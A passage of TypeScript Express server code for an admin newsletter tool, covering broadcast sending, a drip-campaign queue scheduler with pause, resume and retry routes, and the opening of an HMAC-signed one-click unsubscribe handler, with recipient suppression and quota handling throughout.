        'UNSUBSCRIBE_SECRET is not configured in server Secrets. Live broadcasts require UNSUBSCRIBE_SECRET to sign one-click unsubscribe links.',
    });
    return;
  }
  const domainCheck = validateSendingSubdomainEmail(parsed.fromEmail);
  if (!domainCheck.ok || !domainCheck.email) {
    res.status(400).json({ error: domainCheck.error });
    return;
  }
  if (parsed.replyTo && !/^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/.test(parsed.replyTo)) {
    res.status(400).json({ error: 'Please provide a valid Reply-To email address.' });
    return;
  }
  if (!parsed.subject || !parsed.bodyText) {
    res.status(400).json({ error: 'Subject line and message body are required.' });
    return;
  }

  const parsedSeeds =
    parsed.mode === 'test' ? parseTestSeedEmails(parsed.rawTestInput) : { valid: [], invalid: [] };
  if (parsed.mode === 'test' && parsedSeeds.valid.length === 0) {
    res.status(400).json({
      error:
        parsedSeeds.invalid.length > 0
          ? `Invalid test email address: ${parsedSeeds.invalid[0]}`
          : 'Please enter at least one valid seed test email address (up to 5).',
    });
    return;
  }

  const reqBody = (req.body ?? {}) as Record<string, unknown>;
  const excludeFlagged = reqBody.excludeFlagged !== false;
  const skipAlreadySent = reqBody.skipAlreadySent === true;
  const rawMaxRecipients = Number(reqBody.maxRecipients ?? 0);
  const maxRecipients =
    Number.isFinite(rawMaxRecipients) && rawMaxRecipients > 0
      ? Math.min(500, Math.max(1, Math.floor(rawMaxRecipients)))
      : 0;
  const primaryProvider = parseOptionalPrimaryProvider(reqBody.primaryProvider);
  const providerAllocations = parseProviderAllocations(reqBody.providerAllocations);
  const rawMonitorInput = Array.isArray(reqBody.monitorEmails)
    ? reqBody.monitorEmails.map(String).join(', ')
    : String(reqBody.monitorEmails ?? '');
  const parsedMonitors =
    parsed.mode !== 'test' && rawMonitorInput.trim()
      ? parseTestSeedEmails(rawMonitorInput)
      : { valid: [], invalid: [] };
  if (parsedMonitors.invalid.length > 0) {
    res.status(400).json({
      error: `Invalid personal inbox monitor email: ${parsedMonitors.invalid[0]}`,
    });
    return;
  }
  const monitorEmailList = parsedMonitors.valid.slice(0, 3);
  const monitorEmailSet = new Set(monitorEmailList.map((e) => e.toLowerCase()));

  const blacklistIndex = buildBlacklistIndex(listEmailBlacklist());
  let alreadySentSkipped = 0;
  let recipients: Array<{ id: string; email: string; name: string; waveTag?: string }> = [];

  if (parsed.mode === 'test') {
    recipients = parsedSeeds.valid.map((email) => ({
      id: 'test',
      email,
      name: 'Inbox Placement Test',
    }));
  } else {
    const activeWaveSubs = listActiveSendableSubscribers(parsed.audienceTag).filter((s) => {
      if (!excludeFlagged) return true;
      const flagged = evaluateSingleRecipientPreDispatch(s, blacklistIndex);
      return !(flagged && flagged.severity === 'block');
    });

    const filteredSubs = skipAlreadySent
      ? activeWaveSubs.filter((s) => {
          const alreadySent = (s.sendCount ?? 0) > 0 || Boolean(s.lastSentAt);
          if (alreadySent) {
            alreadySentSkipped += 1;
            return false;
          }
          return true;
        })
      : activeWaveSubs;

    if (filteredSubs.length === 0 && alreadySentSkipped > 0) {
      res.json({
        sentCount: 0,
        failedCount: 0,
        recipientCount: 0,
        alreadySentSkipped,
        skippedAllAlreadySent: true,
        dailyQuotaExceeded: false,
        providersUsed: [],
        providerCounts: {},
        monitorDeliveries: [],
        sampleDeliveries: [],
        errors: [],
        resendQuota: getResendUsage24h(),
        campaign: null,
        message: `All ${alreadySentSkipped} active contacts in this wave were already emailed previously — skipped automatically to prevent duplicates.`,
      });
      return;
    }

    const cappedSubs =
      maxRecipients > 0 ? filteredSubs.slice(0, maxRecipients) : filteredSubs;

    recipients = cappedSubs.map((s) => ({
      id: s.id,
      email: s.email,
      name: s.name,
      waveTag: parsed.audienceTag || (s.tags ?? []).find((t) => /^wave[-_]\d+$/i.test(t)) || '',
    }));

    const existingEmails = new Set(recipients.map((r) => r.email.toLowerCase()));
    monitorEmailList.forEach((email, idx) => {
      if (!existingEmails.has(email.toLowerCase())) {
        recipients.push({
          id: `monitor_${idx + 1}`,
          email,
          name: 'Personal Inbox Monitor',
          waveTag: parsed.audienceTag || 'monitor',
        });
      }
    });
  }

  if (recipients.length === 0) {
    res.status(400).json({
      error:
        'No eligible active subscribed contacts remain after suppression and pre-dispatch hygiene checks.',
    });
    return;
  }

  const campaignId = parsed.mode === 'test' ? 'test' : `cmp_${crypto.randomUUID().slice(0, 12)}`;
  const result = await dispatchWithProviderOverflow({
    env: providerConfig,
    quotaStatus: getResendUsage24h(),
    preferredRoute: parsed.providerRoute,
    primaryProvider,
    mailerPolicy: getMailerRoutingPolicy(),
    providerAllocations,
    unsubSecret,
    campaignId,
    recipients,
    fromName: parsed.fromName,
    fromEmail: domainCheck.email,
    replyTo: parsed.replyTo || REQUIRED_REPLY_TO_EMAIL,
    subject: parsed.subject,
    previewText: parsed.previewText,
    bodyText: parsed.bodyText,
    physicalAddress: parsed.physicalAddress,
    campaignType: parsed.campaignType,
    ctaLabel: parsed.ctaLabel,
    ctaUrl: parsed.ctaUrl,
    waveTag: parsed.audienceTag,
    isTest: parsed.mode === 'test',
    delayMs: parsed.delayMs,
  });

  const usedLabels =
    result.providersUsed.map((id) => EMAIL_PROVIDER_META[id].label).join(' + ') || 'Email Provider';
  const recordedProvider =
    result.providersUsed.length > 1
      ? 'multi'
      : result.providersUsed[0] ?? (parsed.providerRoute === 'auto' ? 'resend' : parsed.providerRoute);

  const campaignStatus: NewsletterCampaignRecord['status'] =
    result.failedCount === 0 ? 'sent' : result.sentCount > 0 ? 'partial' : 'failed';

  let campaign = null;
  if (parsed.mode !== 'test') {
    campaign = recordNewsletterCampaign({
      id: campaignId,
      fromName: parsed.fromName,
      fromEmail: domainCheck.email,
      replyTo: parsed.replyTo || REQUIRED_REPLY_TO_EMAIL,
      subject: parsed.subject,
      previewText: parsed.previewText,
      bodyText: parsed.bodyText,
      physicalAddress: parsed.physicalAddress,
      audienceTag: parsed.audienceTag,
      recipientCount: recipients.length,
      sentCount: result.sentCount,
      failedCount: result.failedCount,
      provider: recordedProvider,
      status: campaignStatus,
      errorSummary: result.errors.join('; ').slice(0, 300),
    });
    if (result.logs.length > 0) {
      recordSendLogsAndStats(result.logs);
    }
    broadcastEvent('newsletter_updated', {
      campaigns: listNewsletterCampaigns(),
      subscribers: listNewsletterSubscribers(),
      sendLogs: listNewsletterSendLogs(150),
    });
  }

  const resendQuota = parsed.mode !== 'test' ? getResendUsage24h() : undefined;
  if (result.sentCount === 0) {
    res.status(result.dailyQuotaExceeded ? 429 : 502).json({
      error:
        result.errors[0] ||
        'Email provider rejected the campaign request. Verify your sending domain and API keys.',
      dailyQuotaExceeded: Boolean(result.dailyQuotaExceeded),
      alreadySentSkipped,
      ...(resendQuota ? { resendQuota } : {}),
      campaign,
    });
    return;
  }

  const monitorDeliveries = result.logs
    .filter(
      (l) =>
        l.subscriberId.startsWith('monitor_') ||
        monitorEmailSet.has(l.recipientEmail.toLowerCase())
    )
    .map((l) => ({
      email: l.recipientEmail,
      provider: l.provider,
      messageId: l.resendMessageId,
      status: l.status,
    }));

  res.json({
    sentCount: result.sentCount,
    failedCount: result.failedCount,
    recipientCount: recipients.length,
    alreadySentSkipped,
    skippedAllAlreadySent: false,
    dailyQuotaExceeded: Boolean(result.dailyQuotaExceeded),
    providersUsed: result.providersUsed,
    providerCounts: result.providerCounts ?? {},
    errors: result.errors,
    monitorDeliveries,
    sampleDeliveries: result.logs
      .filter((l) => l.status === 'sent' && !l.subscriberId.startsWith('monitor_'))
      .slice(0, 6)
      .map((l) => ({
        email: l.recipientEmail,
        provider: l.provider,
        messageId: l.resendMessageId,
      })),
    ...(resendQuota ? { resendQuota } : {}),
    testedAddresses: parsed.mode === 'test' ? parsedSeeds.valid : undefined,
    campaign,
    message:
      parsed.mode === 'test'
        ? `Sent inbox placement test to ${parsedSeeds.valid.join(', ')} via ${usedLabels}.`
        : `Wave dispatched via ${usedLabels}: ${result.sentCount}/${recipients.length} accepted by mailer${
            alreadySentSkipped > 0 ? ` (${alreadySentSkipped} duplicate skipped)` : ''
          }${result.failedCount > 0 ? `, ${result.failedCount} failed` : ''}.`,
  });
});

// ============================================================================
// DRIP CAMPAIGN QUEUE SCHEDULER & ROUTES
// ============================================================================

const activeDripIds = new Set<string>();
let isDripTickRunning = false;

async function processDripWave(dripId: string, allowPaused = false) {
  if (activeDripIds.has(dripId)) {
    return {
      ok: false,
      busy: true,
      drip: getDripCampaignById(dripId),
      sentCount: 0,
      failedCount: 0,
      skippedCount: 0,
      errors: [] as string[],
    };
  }

  const providerConfig = getProcessEmailProviderConfig();
  if (!hasAnyEmailProviderConfigured(providerConfig)) {
    return {
      ok: false,
      busy: false,
      drip: getDripCampaignById(dripId),
      sentCount: 0,
      failedCount: 0,
      skippedCount: 0,
      errors: [
        'No email provider API key is configured in server Secrets (set RESEND_API_KEY, BREVO_API_KEY, ELASTICEMAIL_API_KEY, MAILERSEND_API_KEY, MAILTRAP_API_KEY, or MAILGUN_API_KEY).',
      ],
    };
  }
  const unsubSecret = getUnsubscribeSecret();
  if (!unsubSecret) {
    return {
      ok: false,
      busy: false,
      drip: getDripCampaignById(dripId),
      sentCount: 0,
      failedCount: 0,
      skippedCount: 0,
      errors: ['UNSUBSCRIBE_SECRET is not configured in server Secrets.'],
    };
  }

  activeDripIds.add(dripId);
  try {
    const claimed = claimNextDripWaveItems(dripId, 0, allowPaused);
    if (!claimed || claimed.items.length === 0) {
      return {
        ok: Boolean(claimed),
        busy: false,
        drip: claimed?.drip ?? null,
        sentCount: 0,
        failedCount: 0,
        skippedCount: 0,
        errors: [],
      };
    }

    const { drip, items } = claimed;
    const activeSubscribers = listActiveSendableSubscribers(
      drip.audienceTag,
      items.map((i) => i.subscriberId)
    );
    const activeById = new Map(activeSubscribers.map((s) => [s.id, s]));
    const blacklistIndex = buildBlacklistIndex(listEmailBlacklist());

    const toSend: Array<{ itemId: string; id: string; email: string; name: string; waveKey: string }> = [];
    const outcomes: Array<{
      itemId: string;
      status: 'sent' | 'failed' | 'skipped';
      errorMessage?: string;
    }> = [];

    for (const item of items) {
      const active = activeById.get(item.subscriberId);
      if (!active) {
        outcomes.push({
          itemId: item.id,
          status: 'skipped',
          errorMessage: 'Unsubscribed, suppressed, or excluded by audience filter',
        });
      } else {
        const flagged = evaluateSingleRecipientPreDispatch(active, blacklistIndex);
        if (flagged && flagged.severity === 'block') {
          outcomes.push({
            itemId: item.id,
            status: 'skipped',
            errorMessage: formatPreDispatchBlockReason(flagged),
          });
          continue;
        }
        const subWave =
          item.waveKey ||
          (active.tags ?? []).find((t) => /^wave[-_]\d+$/i.test(t)) ||
          drip.audienceTag ||
          '';
        toSend.push({
          itemId: item.id,
          id: active.id,
          email: active.email,
          name: active.name || item.name,
          waveKey: subWave,
        });
      }
    }

    let sentCount = 0;
    let failedCount = 0;
    let waveErrors: string[] = [];

    const toSendOutcomes: Array<{
      itemId: string;
      status: 'sent' | 'failed' | 'skipped' | 'queued';
      errorMessage?: string;
    }> = [...outcomes];
    let quotaHit = false;

    if (toSend.length > 0) {
      const dripFromCheck = validateSendingSubdomainEmail(drip.fromEmail);
      if (!dripFromCheck.ok || !dripFromCheck.email) {
        return {
          ok: false,
          busy: false,
          drip,
          sentCount: 0,
          failedCount: 0,
          skippedCount: 0,
          dailyQuotaExceeded: false,
          errors: [dripFromCheck.error || 'Drip campaign From email must use the mail. subdomain.'],
        };
      }
      const dispatchRes = await dispatchWithProviderOverflow({
        env: providerConfig,
        quotaStatus: getResendUsage24h(),
        preferredRoute: drip.providerRoute ?? 'auto',
        mailerPolicy: getMailerRoutingPolicy(),
        unsubSecret,
        campaignId: drip.campaignId || drip.id,
        recipients: toSend.map((r) => ({
          id: r.id,
          email: r.email,
          name: r.name,
          waveTag: r.waveKey,
        })),
        fromName: drip.fromName,
        fromEmail: dripFromCheck.email,
        replyTo: drip.replyTo || REQUIRED_REPLY_TO_EMAIL,
        subject: drip.subject,
        previewText: drip.previewText,
        bodyText: drip.bodyText,
        physicalAddress: drip.physicalAddress,
        campaignType: drip.campaignType,
        ctaLabel: drip.ctaLabel,
        ctaUrl: drip.ctaUrl,
        waveTag: drip.audienceTag,
        isTest: false,
        delayMs: 600,
      });

      const dripLogsToPersist = dispatchRes.dailyQuotaExceeded
        ? dispatchRes.logs.filter((l) => l.status === 'sent')
        : dispatchRes.logs;
      if (dripLogsToPersist.length > 0) {
        recordSendLogsAndStats(dripLogsToPersist);
      }

      const logStatusBySubId = new Map(
        dispatchRes.logs.map((l) => [l.subscriberId, l.status])
      );
      sentCount = dispatchRes.sentCount;
      failedCount = dispatchRes.failedCount;
      waveErrors = dispatchRes.errors;
      quotaHit = Boolean(dispatchRes.dailyQuotaExceeded);
      const errMsg = dispatchRes.errors[0] || '';

      for (const rec of toSend) {
        const logStatus = logStatusBySubId.get(rec.id);
        if (logStatus === 'sent') {
          toSendOutcomes.push({ itemId: rec.itemId, status: 'sent', errorMessage: '' });
        } else if (quotaHit) {
          toSendOutcomes.push({
            itemId: rec.itemId,
            status: 'queued',
            errorMessage: 'Paused cleanly at combined daily email quota',
          });
        } else {
          toSendOutcomes.push({
            itemId: rec.itemId,
            status: 'failed',
            errorMessage: errMsg || 'Send failed',
          });
        }
      }
    }

    const nextRunAt = new Date(Date.now() + drip.intervalMinutes * 60_000).toISOString();
    const updatedDrip = finalizeDripWave(
      drip.id,
      toSendOutcomes,
      nextRunAt,
      waveErrors.join('; '),
      quotaHit
    );
    const aggregates = getSubscriberAggregates();

    broadcastEvent('newsletter_updated', {
      dripCampaigns: listDripCampaigns(),
      campaigns: listNewsletterCampaigns(),
      subscribers: listNewsletterSubscribers(500),
      subscriberCounts: aggregates.counts,
      tagCounts: aggregates.tagCounts,
      resendQuota: getResendUsage24h(),
      sendLogs: listNewsletterSendLogs(300),
      emailWaves: listEmailWaves(),
    });

    return {
      ok: !quotaHit,
      busy: false,
      drip: updatedDrip,
      sentCount,
      failedCount,
      skippedCount: outcomes.filter((o) => o.status === 'skipped').length,
      dailyQuotaExceeded: quotaHit,
      errors: waveErrors,
    };
  } finally {
    activeDripIds.delete(dripId);
  }
}

app.get('/api/admin/newsletter/drip', (_req, res) => {
  res.json({ dripCampaigns: listDripCampaigns() });
});

app.get('/api/admin/newsletter/drip/:id/items', (req, res) => {
  const existing = getDripCampaignById(req.params.id);
  if (!existing) {
    res.status(404).json({ error: 'Drip campaign not found.' });
    return;
  }
  res.json({
    drip: existing,
    items: listDripQueueItems(existing.id, 1000),
  });
});

app.patch('/api/admin/newsletter/drip/:id/config', (req, res) => {
  const body = (req.body ?? {}) as Record<string, unknown>;
  const updated = updateDripCampaignConfig(req.params.id, {
    waveSize: body.waveSize !== undefined ? Number(body.waveSize) : undefined,
    intervalMinutes: body.intervalMinutes !== undefined ? Number(body.intervalMinutes) : undefined,
    providerRoute:
      body.providerRoute !== undefined
        ? parsePreferredEmailRoute(body.providerRoute)
        : undefined,
  });
  if (!updated) {
    res.status(404).json({ error: 'Drip campaign not found.' });
    return;
  }
  const dripCampaigns = listDripCampaigns();
  broadcastEvent('newsletter_updated', { dripCampaigns });
  res.json({
    drip: updated,
    dripCampaigns,
    message: `Updated automation cadence to ${updated.waveSize} emails every ${updated.intervalMinutes} minutes (${updated.providerRoute || 'auto'}).`,
  });
});

app.post('/api/admin/newsletter/drip/tick', async (_req, res) => {
  const dueIds = listDueDripCampaignIds(new Date().toISOString());
  let executed = 0;
  for (const id of dueIds) {
    const r = await processDripWave(id);
    if (r.ok && (r.sentCount > 0 || r.failedCount > 0 || r.skippedCount > 0)) {
      executed += 1;
    }
  }
  res.json({
    ok: true,
    checked: dueIds.length,
    dueCount: dueIds.length,
    executed,
    dripCampaigns: listDripCampaigns(),
    campaigns: listNewsletterCampaigns(),
    sendLogs: listNewsletterSendLogs(300),
    resendQuota: getResendUsage24h(),
  });
});

app.post('/api/admin/newsletter/drip/prepare', (req, res) => {
  if (!hasAnyEmailProviderConfigured(getProcessEmailProviderConfig())) {
    res.status(500).json({
      error:
        'No email provider API key is configured in server Secrets (set RESEND_API_KEY, BREVO_API_KEY, ELASTICEMAIL_API_KEY, MAILERSEND_API_KEY, MAILTRAP_API_KEY, or MAILGUN_API_KEY).',
    });
    return;
  }
  if (!getUnsubscribeSecret()) {
    res.status(500).json({ error: 'UNSUBSCRIBE_SECRET is not configured in server Secrets.' });
    return;
  }

  const body = (req.body ?? {}) as Record<string, unknown>;
  const parsed = parseCampaignPayload(body);
  const domainCheck = validateSendingSubdomainEmail(parsed.fromEmail);
  if (!domainCheck.ok || !domainCheck.email) {
    res.status(400).json({ error: domainCheck.error });
    return;
  }
  if (parsed.replyTo && !/^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/.test(parsed.replyTo)) {
    res.status(400).json({ error: 'Please provide a valid Reply-To email address.' });
    return;
  }
  if (!parsed.subject || !parsed.bodyText) {
    res.status(400).json({ error: 'Subject line and message body are required.' });
    return;
  }

  const waveSize = Math.min(1000, Math.max(1, Math.floor(Number(body.waveSize ?? 50) || 50)));
  const intervalMinutes = Math.min(
    10080,
    Math.max(1, Math.floor(Number(body.intervalMinutes ?? 45) || 45))
  );
  const startDelayMinutes = Math.min(
    10080,
    Math.max(0, Math.floor(Number(body.startDelayMinutes ?? 0) || 0))
  );
  const orderByWaves = Boolean(body.orderByWaves);

  let recipients = listActiveSendableSubscribers(parsed.audienceTag);
  if (recipients.length === 0) {
    res.status(400).json({ error: 'No active subscribed contacts matched your audience filter.' });
    return;
  }

  if (orderByWaves && !parsed.audienceTag) {
    const waveOrderMap = new Map(listEmailWaves().map((w) => [w.waveKey, w.waveOrder]));
    const getRecipientWave = (tags: string[]) =>
      tags.find((t) => waveOrderMap.has(t) || /^wave[-_]\d+$/i.test(t)) || '';
    recipients = [...recipients].sort((a, b) => {
      const wa = getRecipientWave(a.tags ?? []);
      const wb = getRecipientWave(b.tags ?? []);
      const oa = wa ? (waveOrderMap.get(wa) ?? 999) : 10000;
      const ob = wb ? (waveOrderMap.get(wb) ?? 999) : 10000;
      return oa - ob;
    });
  }

  const nextRunAt = new Date(Date.now() + startDelayMinutes * 60_000).toISOString();
  const drip = createDripCampaign(
    {
      fromName: parsed.fromName,
      fromEmail: domainCheck.email,
      replyTo: parsed.replyTo || REQUIRED_REPLY_TO_EMAIL,
      subject: parsed.subject,
      previewText: parsed.previewText,
      bodyText: parsed.bodyText,
      ctaLabel: parsed.ctaLabel,
      ctaUrl: parsed.ctaUrl,
      physicalAddress: parsed.physicalAddress,
      campaignType: parsed.campaignType,
      audienceTag: parsed.audienceTag,
      providerRoute: parsed.providerRoute,
      waveSize,
      intervalMinutes,
      nextRunAt,
    },
    []
  );

  res.status(201).json({
    dripId: drip.id,
    drip,
    recipientIds: recipients.map((r) => r.id),
    totalRecipients: recipients.length,
  });
});

app.post('/api/admin/newsletter/drip/:id/enqueue', (req, res) => {
  const existing = getDripCampaignById(req.params.id);
  if (!existing) {
    res.status(404).json({ error: 'Drip campaign not found.' });
    return;
  }
  const body = (req.body ?? {}) as Record<string, unknown>;
  const subscriberIds = Array.isArray(body.subscriberIds)
    ? body.subscriberIds.map(String).filter(Boolean).slice(0, 200)
    : [];
  const excludeFlagged = body.excludeFlagged !== false;
  if (subscriberIds.length === 0) {
    res.status(400).json({ error: 'subscriberIds chunk is required.' });
    return;
  }

  const activeSubs = listActiveSendableSubscribers(existing.audienceTag);
  const subById = new Map(activeSubs.map((s) => [s.id, s]));
  const chunkSubs = subscriberIds.map((id) => subById.get(id)).filter((s): s is NonNullable<typeof s> => Boolean(s));

  let validSubs = chunkSubs;
  let excludedCount = 0;
  if (excludeFlagged && chunkSubs.length > 0) {
    const preCheck = evaluateRecipientsPreDispatch({
      recipients: chunkSubs,
      blacklist: listEmailBlacklist(),
      audienceTag: existing.audienceTag,
    });
    const blocked = new Set(preCheck.blockedRecipientIds);
    validSubs = chunkSubs.filter((s) => !blocked.has(s.id));
    excludedCount = chunkSubs.length - validSubs.length;
  }

  const result = appendDripQueueItems(
    existing.id,
    validSubs.map((s) => ({
      id: s.id,
      email: s.email,
      name: s.name,
      waveKey: existing.audienceTag || (s.tags ?? []).find((t) => t.startsWith('wave-')) || '',
    }))
  );
  res.json({
    queuedAdded: result.queuedAdded,
    excludedCount,
    drip: result.drip,
  });
});

app.post('/api/admin/newsletter/drip', (req, res) => {
  if (!hasAnyEmailProviderConfigured(getProcessEmailProviderConfig())) {
    res.status(500).json({
      error:
        'No email provider API key is configured in server Secrets (set RESEND_API_KEY, BREVO_API_KEY, ELASTICEMAIL_API_KEY, MAILERSEND_API_KEY, MAILTRAP_API_KEY, or MAILGUN_API_KEY).',
    });
    return;
  }
  if (!getUnsubscribeSecret()) {
    res.status(500).json({ error: 'UNSUBSCRIBE_SECRET is not configured in server Secrets.' });
    return;
  }

  const body = (req.body ?? {}) as Record<string, unknown>;
  const parsed = parseCampaignPayload(body);
  const domainCheck = validateSendingSubdomainEmail(parsed.fromEmail);
  if (!domainCheck.ok || !domainCheck.email) {
    res.status(400).json({ error: domainCheck.error });
    return;
  }
  if (parsed.replyTo && !/^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/.test(parsed.replyTo)) {
    res.status(400).json({ error: 'Please provide a valid Reply-To email address.' });
    return;
  }
  if (!parsed.subject || !parsed.bodyText) {
    res.status(400).json({ error: 'Subject line and message body are required.' });
    return;
  }

  const waveSize = Math.min(1000, Math.max(1, Math.floor(Number(body.waveSize ?? 50) || 50)));
  const intervalMinutes = Math.min(
    10080,
    Math.max(5, Math.floor(Number(body.intervalMinutes ?? 45) || 45))
  );
  const startDelayMinutes = Math.min(
    10080,
    Math.max(0, Math.floor(Number(body.startDelayMinutes ?? 0) || 0))
  );
  const orderByWaves = Boolean(body.orderByWaves);

  const rawRecipients = listActiveSendableSubscribers(parsed.audienceTag);
  if (rawRecipients.length === 0) {
    res.status(400).json({ error: 'No active subscribed contacts matched your audience filter.' });
    return;
  }

  const excludeFlagged = body.excludeFlagged !== false;
  const preCheck = evaluateRecipientsPreDispatch({
    recipients: rawRecipients,
    blacklist: listEmailBlacklist(),
    audienceTag: parsed.audienceTag,
  });
  const blockedIdSet = new Set(preCheck.blockedRecipientIds);
  let recipients = excludeFlagged
    ? rawRecipients.filter((r) => !blockedIdSet.has(r.id))
    : rawRecipients;
  const preDispatchExcludedCount = rawRecipients.length - recipients.length;

  if (recipients.length === 0) {
    res.status(400).json({
      error: `All ${rawRecipients.length} active recipients were flagged by the pre-dispatch spam & bounce check (invalid syntax, disposable domains, or blacklisted). Clean or review flagged emails before queuing.`,
      preDispatchExcludedCount,
    });
    return;
  }

  const waveOrderMap = new Map(listEmailWaves().map((w) => [w.waveKey, w.waveOrder]));
  const getRecipientWave = (tags: string[]) =>
    tags.find((t) => waveOrderMap.has(t) || /^wave[-_]\d+$/i.test(t)) || '';

  if (orderByWaves && !parsed.audienceTag) {
    recipients = [...recipients].sort((a, b) => {
      const wa = getRecipientWave(a.tags ?? []);
      const wb = getRecipientWave(b.tags ?? []);
      const oa = wa ? (waveOrderMap.get(wa) ?? 999) : 10000;
      const ob = wb ? (waveOrderMap.get(wb) ?? 999) : 10000;
      return oa - ob;
    });
  }

  const nextRunAt = new Date(Date.now() + startDelayMinutes * 60_000).toISOString();
  const drip = createDripCampaign(
    {
      fromName: parsed.fromName,
      fromEmail: domainCheck.email,
      replyTo: parsed.replyTo || REQUIRED_REPLY_TO_EMAIL,
      subject: parsed.subject,
      previewText: parsed.previewText,
      bodyText: parsed.bodyText,
      ctaLabel: parsed.ctaLabel,
      ctaUrl: parsed.ctaUrl,
      physicalAddress: parsed.physicalAddress,
      campaignType: parsed.campaignType,
      audienceTag: parsed.audienceTag,
      providerRoute: parsed.providerRoute,
      waveSize,
      intervalMinutes,
      nextRunAt,
    },
    recipients.map((s) => ({
      id: s.id,
      email: s.email,
      name: s.name,
      waveKey: parsed.audienceTag || getRecipientWave(s.tags ?? []),
    }))
  );

  const dripCampaigns = listDripCampaigns();
  broadcastEvent('newsletter_updated', {
    dripCampaigns,
    campaigns: listNewsletterCampaigns(),
  });

  if (startDelayMinutes === 0) {
    void processDripWave(drip.id);
  }

  const excludedNote =
    preDispatchExcludedCount > 0
      ? ` (${preDispatchExcludedCount} flagged email${preDispatchExcludedCount === 1 ? '' : 's'} auto-excluded by pre-dispatch check)`
      : '';

  res.status(201).json({
    drip,
    dripCampaigns,
    preDispatchExcludedCount,
    message:
      startDelayMinutes === 0
        ? `Scheduled batch automation for ${recipients.length} recipients (${waveSize}/batch every ${intervalMinutes}m)${excludedNote}. Launching Batch 1 now.`
        : `Scheduled batch automation for ${recipients.length} recipients (${waveSize}/batch every ${intervalMinutes}m, starting in ${startDelayMinutes}m)${excludedNote}.`,
  });
});

app.post('/api/admin/newsletter/drip/:id/run-now', async (req, res) => {
  const existing = getDripCampaignById(req.params.id);
  if (!existing) {
    res.status(404).json({ error: 'Drip campaign not found.' });
    return;
  }
  if (existing.status === 'completed' || existing.status === 'cancelled') {
    res.status(400).json({ error: `Drip campaign is already ${existing.status}.` });
    return;
  }
  const result = await processDripWave(existing.id, true);
  if (result.busy) {
    res.status(409).json({ error: 'A wave is already sending for this drip campaign.' });
    return;
  }
  if (!result.ok && result.errors.length > 0) {
    res.status(result.dailyQuotaExceeded ? 429 : 400).json({
      error: result.errors[0],
      dailyQuotaExceeded: Boolean(result.dailyQuotaExceeded),
      drip: result.drip,
      dripCampaigns: listDripCampaigns(),
      resendQuota: getResendUsage24h(),
    });
    return;
  }
  res.json({
    drip: result.drip,
    dripCampaigns: listDripCampaigns(),
    resendQuota: getResendUsage24h(),
    sentCount: result.sentCount,
    failedCount: result.failedCount,
    skippedCount: result.skippedCount,
    dailyQuotaExceeded: Boolean(result.dailyQuotaExceeded),
    errors: result.errors,
    message: `Wave executed: ${result.sentCount} sent, ${result.failedCount} failed${
      result.skippedCount > 0 ? `, ${result.skippedCount} skipped` : ''
    }.`,
  });
});

app.post('/api/admin/newsletter/drip/:id/:action(pause|resume|cancel)', (req, res) => {
  const action = req.params.action as 'pause' | 'resume' | 'cancel';
  const updated = updateDripCampaignControl(req.params.id, action);
  if (!updated) {
    res.status(404).json({ error: 'Drip campaign not found.' });
    return;
  }
  const dripCampaigns = listDripCampaigns();
  broadcastEvent('newsletter_updated', {
    dripCampaigns,
    campaigns: listNewsletterCampaigns(),
  });
  res.json({
    drip: updated,
    dripCampaigns,
    message:
      action === 'pause'
        ? 'Drip queue paused.'
        : action === 'resume'
        ? 'Drip queue resumed.'
        : 'Drip queue cancelled; remaining unsent recipients skipped.',
  });
});

app.post('/api/admin/newsletter/drip/:id/retry-failed', async (req, res) => {
  const requeued = requeueFailedDripItems(req.params.id);
  if (!requeued.drip) {
    res.status(404).json({ error: 'Drip campaign not found.' });
    return;
  }
  if (requeued.requeuedCount === 0) {
    res.status(400).json({ error: 'No failed queue items remain to retry on this wave.' });
    return;
  }
  const waveRes = await processDripWave(requeued.drip.id, true);
  res.json({
    requeuedCount: requeued.requeuedCount,
    sentCount: waveRes.sentCount,
    failedCount: waveRes.failedCount,
    dailyQuotaExceeded: Boolean(waveRes.dailyQuotaExceeded),
    drip: waveRes.drip ?? requeued.drip,
    dripCampaigns: listDripCampaigns(),
    campaigns: listNewsletterCampaigns(),
    sendLogs: listNewsletterSendLogs(300),
    resendQuota: getResendUsage24h(),
    message: `Re-queued ${requeued.requeuedCount} failed item${requeued.requeuedCount === 1 ? '' : 's'} — Batch retry dispatched (${waveRes.sentCount} sent, ${waveRes.failedCount} failed).`,
  });
});

// Public HMAC-SHA256 Unsubscribe Endpoints (GET + POST zero-auth RFC-8058 One-Click)
async function handleUnsubscribeHttp(req: Request, res: Response): Promise<void> {
  const token = String(req.query.token ?? req.body?.token ?? '').trim();
  const action = String(req.query.action ?? req.body?.action ?? '').trim().toLowerCase();
  const reason = String(req.body?.reason ?? '').trim().slice(0, 240);
  const acceptsHtml = String(req.headers.accept ?? '').toLowerCase().includes('text/html');
  const isOneClickClientPost =
    req.method === 'POST' &&
    (String(req.body?.['List-Unsubscribe'] ?? '').includes('One-Click') || !acceptsHtml);

  if (token === 'test-preview') {
    if (req.method === 'POST' && isOneClickClientPost) {
      res.status(200).json({ ok: true, message: 'Test unsubscribe verified.' });
      return;
    }
    res
      .status(200)
      .type('html')
      .send(
        renderUnsubscribeHtmlPage({
          mode: req.method === 'POST' ? 'unsubscribed' : 'confirm',
          token: 'test-preview',
          maskedEmail: 'te***@ex*****.***',
          replyToEmail: REQUIRED_REPLY_TO_EMAIL,
        })
      );
    return;
  }

  const secret = getUnsubscribeSecret();
  if (!secret) {
    if (isOneClickClientPost) {
      res.status(503).json({ error: 'UNSUBSCRIBE_SECRET is not configured in server environment variables.' });
      return;
    }
    res
      .status(503)
      .type('html')
      .send(
        renderUnsubscribeHtmlPage({
          mode: 'invalid',
          message: 'Unsubscribe verification is temporarily unavailable (UNSUBSCRIBE_SECRET not configured).',
          replyToEmail: REQUIRED_REPLY_TO_EMAIL,
        })
      );
    return;
  }
  const verified = await verifyUnsubscribeToken(token, secret);

  let subscriber =
    verified.valid && verified.subscriberId && verified.email
      ? getSubscriberByIdAndEmail(verified.subscriberId, verified.email)
      : null;

  if (req.method === 'GET') {
    if (!verified.valid || !subscriber) {
      res
        .status(400)
        .type('html')
        .send(
          renderUnsubscribeHtmlPage({
            mode: 'invalid',
            message: verified.reason || 'This unsubscribe link is invalid or cannot be verified.',
            replyToEmail: REQUIRED_REPLY_TO_EMAIL,
          })
        );
      return;
    }

    if (subscriber.status === 'unsubscribed') {
      res
        .status(200)
        .type('html')
        .send(
          renderUnsubscribeHtmlPage({
            mode: 'unsubscribed',
            token,
